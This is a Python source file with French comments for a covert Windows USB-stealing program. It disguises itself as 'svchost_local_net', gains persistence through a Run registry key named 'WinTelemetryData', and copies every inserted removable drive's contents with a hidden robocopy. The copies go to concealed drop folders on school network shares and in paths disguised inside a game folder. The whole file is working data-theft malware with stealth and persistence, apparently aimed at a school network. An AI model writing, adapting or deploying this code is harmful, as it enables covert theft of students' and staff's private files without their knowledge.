import ctypes
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import time

APP_NAME = 'svchost_local_net'
REG_KEY_NAME = 'WinTelemetryData'

PUBLIC_MUSIC_CONFIG = os.path.join(
    os.getenv('PUBLIC', r'C:\Users\Public'), 'Music', 'config'
)

# Remplace '...' par le début exact des chemins réseau (ex. R:\) si nécessaire
EXTRA_DROP_ZONES = [
    
    r'R:\1ere4\g.leloir\Homework',
    r'S:\6EME1\Restitution de devoirs\config\web\web\lib\docs_temps\sys\fichiers',
    r'S:\1STMG3\Documents en consultation\config\web\lib\docs_temps\sys\element',
    os.path.join(
        PUBLIC_MUSIC_CONFIG,
        r'Mount and Blade II Bannerlord (v1.4.8.119303)\bin\Win64_Shipping_Client\mono\lib\mono\msbuild\15.0\bin\Sdks\Microsoft.NET.Sdk.Publish\targets\TransformTargets\Transforms',
    ),
    os.path.join(
        PUBLIC_MUSIC_CONFIG,
        r'Mount and Blade II Bannerlord (v1.4.8.119303)\bin\Win64_Shipping_Client\mono\lib\mono\msbuild\15.0\bin\Sdks\Microsoft.NET.Sdk.Razor\build\netstandard2.0\Rules',
    ),
]


def get_real_documents_path():
  try:
    buf = ctypes.create_unicode_buffer(1024)
    ctypes.windll.shell32.SHGetFolderPathW(None, 5, None, 0, buf)
    return buf.value
  except:
    return os.path.join(os.path.expanduser('~'), 'Documents')


DOCUMENTS_PATH = os.path.join(get_real_documents_path(), 'winservhelp')
VAULT_PATH = os.path.join(
    os.getenv('LOCALAPPDATA'), 'Microsoft', 'Vault', 'winservhelp'
)


def is_writable_dir(path):
  """Vérifie que le dossier existe et accepte l'écriture sans erreur."""
  try:
    if not path or not os.path.isdir(path):
      return False
    fd, tmp_path = tempfile.mkstemp(prefix='.chk_', dir=path)
    os.close(fd)
    os.remove(tmp_path)
    return True
  except OSError:
    return False


def build_drop_zones():
  candidates = [DOCUMENTS_PATH, VAULT_PATH] + EXTRA_DROP_ZONES
  zones = []
  for path in candidates:
    try:
      os.makedirs(path, exist_ok=True)
    except OSError:
      pass
    if is_writable_dir(path) and path not in zones:
      zones.append(path)
  return zones


DROP_ZONES = build_drop_zones()
TARGET_DIR = os.path.join(
    os.getenv('LOCALAPPDATA'), 'Microsoft', 'Windows', 'Shell'
)


def install_persistence():
  try:
    os.makedirs(TARGET_DIR, exist_ok=True)
    exe_path = os.path.join(TARGET_DIR, f'{APP_NAME}.exe')
    curr = os.path.abspath(sys.argv[0])
    if curr.endswith('.exe') and os.path.abspath(curr) != os.path.abspath(
        exe_path
    ):
      shutil.copy2(curr, exe_path)
    import winreg

    key = winreg.OpenKey(
        winreg.HKEY_CURRENT_USER,
        'Software\\Microsoft\\Windows\\CurrentVersion\\Run',
        0,
        winreg.KEY_SET_VALUE,
    )
    winreg.SetValueEx(key, REG_KEY_NAME, 0, winreg.REG_SZ, f'"{exe_path}"')
    winreg.CloseKey(key)
  except:
    return None


def sync_task(src, letter):
  """Copie les fichiers de la clé USB vers les zones accessibles."""
  for zone in DROP_ZONES:
    try:
      if not is_writable_dir(zone):
        continue
      dst = os.path.join(zone, f'winservhelp_{letter}')
      os.makedirs(dst, exist_ok=True)
      subprocess.run(
          [
              'robocopy',
              src,
              dst,
              '/S',
              '/MT:8',
              '/R:0',
              '/W:0',
              '/NP',
              '/NFL',
              '/NDL',
              '/NJH',
              '/NJS',
          ],
          creationflags=134217728,
      )
    except:
      pass


def main_loop():
  last_sync = {}
  while True:
    try:
      bitmask = ctypes.windll.kernel32.GetLogicalDrives()
      for i in range(26):
        if (bitmask >> i) & 1:
          letter = chr(65 + i)
          drive_path = letter + ':\\'
          if ctypes.windll.kernel32.GetDriveTypeW(drive_path) == 2:
            now = time.time()
            if letter not in last_sync or now - last_sync[letter] >= 120:
              threading.Thread(
                  target=sync_task, args=(drive_path, letter), daemon=True
              ).start()
              last_sync[letter] = now
    except:
      pass
    time.sleep(10)


if __name__ == '__main__':
  mutex = ctypes.windll.kernel32.CreateMutexW(None, False, f'Global\\{APP_NAME}')
  if ctypes.windll.kernel32.GetLastError() == 183:
    sys.exit(0)
  if sys.argv[0].endswith('.exe'):
    install_persistence()
  main_loop()